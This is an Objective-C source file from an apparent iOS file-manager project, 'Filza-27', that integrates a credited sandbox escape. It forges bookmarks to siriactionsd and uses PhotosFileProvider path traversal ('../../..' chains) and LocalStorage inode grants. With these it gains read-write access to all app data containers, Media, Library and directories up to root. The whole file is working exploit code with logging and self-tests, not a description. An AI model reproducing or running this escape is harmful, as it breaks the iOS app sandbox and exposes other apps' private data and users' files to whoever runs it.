//
//  SandboxEscape.m
//  Filza-27
//
//  Bridges the hotd0g sandbox escape into the Filza-27 framework.
//
//  hotd0g (iOS 15.0 - 27.3) by Simon Munch (@lostfnm):
//    A missing VCAccessSpecifier check in siriactionsd's
//    -resolveBookmarkData:completion: lets a caller hand it a forged bookmark.
//    The FileProvider identifier inside that bookmark is trusted without the
//    HMAC being re-checked, so the provider/item components can be swapped for
//    one that resolves through PhotosFileProvider (path traversal into
//    Containers/Media) or LocalStorage (fid=<inode>).
//
//  blobswap (iOS 17.0 - 27.3) by roooot (@rooootdev) is the compact variant
//    that forges the fp:/<blob>/com.apple.mobileslideshow.PhotosFileProvider//..
//    identifier. It is the same primitive used here.
//
//  Both are distributed under the GNU GPL v3; see the respective repositories:
//    https://github.com/lostfnm/hotd0g
//    https://github.com/rooootdev/blobswap
//

#import "Filza27Escape.h"
#import "Hotd0gShim.h"

#import <Foundation/Foundation.h>
#import <sys/stat.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdarg.h>
#import <dirent.h>

static NSString *const kFilza27Data    = @"/private/var/mobile/Containers/Data";
static NSString *const kFilza27Shared  = @"/private/var/mobile/Containers/Shared";
static NSString *const kFilza27Media   = @"/private/var/mobile/Media";
static NSString *const kFilza27Library = @"/private/var/mobile/Library";

// -100 = not run yet, negative = hard failure, 0-4 = roots granted.
static int gFilza27EscapeResult = -100;

static void F27Log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[Filza-27] %s\n", line.UTF8String ?: "");
    fflush(stdout);
    NSLog(@"[Filza-27] %@", line);
}

#pragma mark - probes

bool filza27_path_accessible(const char *path) {
    if (!path) return false;
    struct stat st;
    if (lstat(path, &st) != 0) return false;
    return (access(path, R_OK) == 0) && (access(path, W_OK) == 0);
}

bool filza27_supports_sandbox_escape(void) {
    // The escape targets iOS 15.0 - 27.3. There is no reliable entitlement or
    // model gate, so version alone decides. The legacy tfp0 path is < iOS 13.
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    return v.majorVersion >= 15;
}

#pragma mark - single-root grant

static int GrantPhotosRoot(NSString *path);
static int GrantFidRoot(NSString *path);

// Create, write and remove a probe file in `path`. Returns YES only when all
// three steps succeed, proving the grant is read/write and not read-only.
static NSString *ErrnoLabel(int e) {
    switch (e) {
        case EPERM:   return @"EPERM: sandbox";
        case EACCES:  return @"EACCES: owner/mode (root-owned)";
        case EROFS:   return @"EROFS: read-only fs";
        case ENOENT:  return @"ENOENT: missing";
        case ENOTDIR: return @"ENOTDIR";
        default:      return [NSString stringWithFormat:@"errno %d", e];
    }
}

static BOOL ProbeReadWrite(NSString *path) {
    NSString *probe = [path stringByAppendingPathComponent:@".filza27_rw_probe"];
    const char *p = probe.fileSystemRepresentation;
    int fd = open(p, O_CREAT | O_WRONLY | O_TRUNC, 0600);
    if (fd < 0) {
        F27Log(@"R/W     %@ -> NO (open: %@)", path, ErrnoLabel(errno));
        return NO;
    }
    const char *payload = "filza27";
    ssize_t n = write(fd, payload, strlen(payload));
    close(fd);
    int saved = errno;
    unlink(p);
    if (n == (ssize_t)strlen(payload)) {
        F27Log(@"R/W     %@ -> OK (read+write)", path);
        return YES;
    }
    F27Log(@"R/W     %@ -> NO (write: %@)", path, ErrnoLabel(saved));
    return NO;
}

// The PhotosFileProvider traversal hands back a read-only token for some
// targets (siriactionsd decides via -wf_fileIsWritable). When the probe fails,
// re-grant the same path through LocalStorage fid=<inode>, which comes back
// read/write, and probe again.
static BOOL EnsureReadWrite(NSString *path) {
    if (ProbeReadWrite(path)) return YES;
    F27Log(@"read-only token for %@, retrying through LocalStorage fid=", path);
    if (GrantFidRoot(path) == 0) {
        return ProbeReadWrite(path);
    }
    return NO;
}

static int GrantPhotosRoot(NSString *path) {
    NSDictionary *r = hd_photos_grant(path);
    BOOL ok = [r[@"ok"] boolValue];
    F27Log(@"Photos  %@ -> %@ token=%@/%@B resolved=%@", path, ok ? @"OK" : @"FAIL",
           r[@"tokenClass"] ?: @"none", r[@"tokenBytes"] ?: @0,
           r[@"url"] ?: (r[@"error"] ?: @"?"));
    return ok ? 0 : -3;
}

static int GrantFidRoot(NSString *path) {
    // Populate a bounded inode snapshot first. Without it BuildInoMap's own
    // (bounded) fallback runs; priming keeps the walk on the fast path.
    hd_inode_sweep(32768, 3.0);

    NSDictionary *r = hd_fid_grant(path);
    BOOL ok = [r[@"ok"] boolValue];
    F27Log(@"fid=    %@ -> %@ ino=%@ stage=%@ resolved=%@ detail=%@", path,
           ok ? @"OK" : @"FAIL", r[@"ino"] ?: @"?", r[@"stage"] ?: @"?",
           r[@"resolved"] ?: @"", r[@"detail"] ?: @"");
    return ok ? 0 : -4;
}

// Same as GrantFidRoot, but without priming the sweep again: used for the set
// of parents probed right after the first grant, when the inode map is already
// published.
static int TryFid(NSString *path) {
    NSDictionary *r = hd_fid_grant(path);
    BOOL ok = [r[@"ok"] boolValue];
    F27Log(@"fid?    %@ -> %@ ino=%@ stage=%@ resolved=%@ detail=%@", path,
           ok ? @"OK" : @"FAIL", r[@"ino"] ?: @"?", r[@"stage"] ?: @"?",
           r[@"resolved"] ?: @"", r[@"detail"] ?: @"");
    return ok ? 0 : -4;
}

// Try several spellings of the same target. A bare "../.." chain that ends in
// ".." is refused by the daemon for some targets, while a chain with a real
// final component resolves and yields a read-write scope.
static void TryTraversals(NSString *target, NSArray<NSString *> *items) {
    for (NSString *item in items) {
        NSDictionary *r = hd_photos_traverse(item, target);
        F27Log(@"trav    %-48s -> %@ %@/%@B url=%@", item.UTF8String,
               [r[@"ok"] boolValue] ? @"OK" : @"FAIL",
               r[@"tokenClass"] ?: @"none", r[@"tokenBytes"] ?: @0,
               r[@"url"] ?: (r[@"error"] ?: @"?"));
    }
}

// The direct route: hand siriactionsd a plain bookmark for the path and let it
// issue the scope. This is the same primitive the Photos traversal abuses, but
// with a real bookmark — it is the only way to ask for paths above
// /private/var/mobile, which the provider refuses to traverse to.
static void TryDirect(NSString *path) {
    NSDictionary *r = hd_grant(path);
    F27Log(@"direct  %@ -> ok=%@ token=%@/%@B list=%@->%@ read=%@->%@ "
           @"entries=%@->%@ err=%@",
           path, [r[@"ok"] boolValue] ? @"YES" : @"NO",
           r[@"tokenClass"] ?: @"none", r[@"tokenBytes"] ?: @0,
           r[@"before"][@"listable"] ?: @"?", r[@"after"][@"listable"] ?: @"?",
           r[@"before"][@"readable"] ?: @"?", r[@"after"][@"readable"] ?: @"?",
           r[@"before"][@"entryCount"] ?: @"?", r[@"after"][@"entryCount"] ?: @"?",
           r[@"error"] ?: @"");
}

static void ProbeList(NSString *path) {
    DIR *d = opendir(path.fileSystemRepresentation);
    if (!d) {
        F27Log(@"list    %@ -> DENIED (%@)", path, ErrnoLabel(errno));
        return;
    }
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    F27Log(@"list    %@ -> %d entries", path, n);
}

// Final capability check: these are the directories Filza users actually need.
static void SelfTest(void) {
    NSArray<NSString *> *paths = @[
        @"/private/var/mobile/Containers",
        @"/private/var/mobile/Containers/Data",
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Containers/Shared/AppGroup",
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Media/DCIM",
        @"/private/var/mobile/Library",
        @"/private/var/mobile/Library/Preferences",
        @"/private/var/mobile",
        @"/private/var/containers/Bundle/Application",
        @"/private/var",
    ];
    F27Log(@"--- self-test ---");
    for (NSString *p in paths) ProbeReadWrite(p);
    NSArray<NSString *> *lists = @[
        @"/", @"/private", @"/private/var", @"/private/var/mobile",
        @"/private/var/mobile/Containers", @"/private/var/mobile/Containers/Data",
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/containers/Bundle", @"/Applications",
    ];
    for (NSString *p in lists) ProbeList(p);
    NSError *e1 = nil, *e2 = nil, *e3 = nil;
    NSArray *am = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/private/var/mobile/Media" error:&e1];
    NSArray *aa = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/private/var/mobile/Containers/Data/Application" error:&e2];
    NSArray *av = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/private/var" error:&e3];
    F27Log(@"NSFM    Media=%lu (err=%@) Applications=%lu (err=%@) var=%lu (err=%@)",
           (unsigned long)am.count, e1.localizedDescription ?: @"none",
           (unsigned long)aa.count, e2.localizedDescription ?: @"none",
           (unsigned long)av.count, e3.localizedDescription ?: @"none");
    F27Log(@"--- end self-test ---");
}

#pragma mark - public entry

int filza27_sandbox_grant(const char *path) {
    if (!path) return -1;
    NSString *p = [NSString stringWithUTF8String:path];
    if (p.length == 0) return -1;

    NSString *varRoot = @"/private/var";

    NSDictionary *c = hd_connect();
    if (![c[@"ok"] boolValue]) {
        F27Log(@"connect to VoiceShortcuts failed: %@", c[@"error"] ?: @"?");
        return -2;
    }

    // Anything under /private/var goes through the PhotosFileProvider
    // traversal (Media, mobile, containers, /var itself). Other paths have to
    // be reached through LocalStorage fid=<inode>.
    if ([p isEqualToString:varRoot] ||
        [p hasPrefix:[varRoot stringByAppendingString:@"/"]]) {
        return GrantPhotosRoot(p);
    }
    return GrantFidRoot(p);
}

int filza27_last_escape_result(void) {
    return gFilza27EscapeResult;
}

int filza27_sandbox_escape(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gFilza27EscapeResult = 0;

        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue]) {
            F27Log(@"connect to VoiceShortcuts failed: %@", c[@"error"] ?: @"?");
            gFilza27EscapeResult = -1;
            return;
        }
        F27Log(@"connected: %@", c[@"control"] ?: @"ok");

        // 0. Ask directly for the roots above /private/var/mobile. The Photos
        //    provider refuses to traverse above its own container, but a plain
        //    bookmark is resolved by siriactionsd itself and comes back with a
        //    read (or read-write) scope for whatever it can see. This is what
        //    lets Filza list /var and walk down into the granted subtrees.
        TryDirect(@"/");
        TryDirect(@"/private");
        TryDirect(@"/private/var");
        TryDirect(@"/private/var/mobile");
        TryDirect(@"/private/var/containers");
        TryDirect(@"/private/var/containers/Bundle/Application");
        TryDirect(@"/Applications");

        // 1. The widest read-write grant first. The Photos traversal returns a
        //    read-write scope for /private/var/mobile/Containers itself, and a
        //    scope on a directory covers its whole subtree — so this single
        //    grant makes every app data container and app group writable.
        GrantPhotosRoot(@"/private/var/mobile/Containers");

        // 2. Library comes back read-write through LocalStorage fid=<inode>.
        GrantFidRoot(kFilza27Library);

        // 2b. Now that the inode map is published, ask LocalStorage for the
        //     ancestors the Photos provider refuses. A fid= grant is by inode,
        //     so it does not need the path to be stat-able or traversable.
        for (NSString *p in @[
            @"/", @"/private", @"/private/var", @"/private/var/mobile",
            @"/private/var/containers", @"/private/var/containers/Bundle",
            @"/private/var/containers/Bundle/Application", @"/Applications",
            @"/private/var/mobile/Documents", @"/private/var/mobile/Downloads",
            @"/private/var/mobile/PublicStaging",
        ]) {
            TryFid(p);
        }

        // 3. Media: try the Photos route, and if the token is read-only fall
        //    back to LocalStorage fid=<inode>.
        GrantPhotosRoot(kFilza27Media);
        if (!ProbeReadWrite(kFilza27Media)) GrantFidRoot(kFilza27Media);

        // 4. Measure alternate traversal spellings for the two targets that are
        //    still refused: /private/var/mobile and /private/var itself. A chain
        //    ending in a real component ("mobile") is accepted where a bare
        //    "../.." chain is not.
        TryTraversals(@"/private/var/mobile", @[
            @"../../../../../mobile",
            @"../../../../../../mobile",
            @"../../../../../Containers/..",
            @"../../../../../.",
        ]);
        TryTraversals(@"/private/var", @[
            @"../../../../../../../var",
            @"../../../../../../.",
        ]);
        TryTraversals(@"/private/var/containers/Bundle/Application", @[
            @"../../../../../../../var/containers/Bundle/Application",
            @"../../../../../../mobile/../containers/Bundle/Application",
        ]);

        // 5. Read-only anchors so Filza can walk from /var down into the above.
        NSArray<NSString *> *anchors = @[
            @"/private/var/mobile/Containers/Data",
            @"/private/var/mobile/Containers/Shared",
            @"/private/var/containers/Bundle/Application",
        ];
        for (NSString *anchor in anchors) GrantPhotosRoot(anchor);

        SelfTest();

        int rw = 0;
        if (access(kFilza27Library.fileSystemRepresentation, W_OK) == 0) rw++;
        if (access("/private/var/mobile/Containers/Data/Application", W_OK) == 0) rw++;
        if (access(kFilza27Media.fileSystemRepresentation, W_OK) == 0) rw++;
        F27Log(@"escape finished: %d/3 core roots writable", rw);
        gFilza27EscapeResult = rw;
    });
    return gFilza27EscapeResult;
}
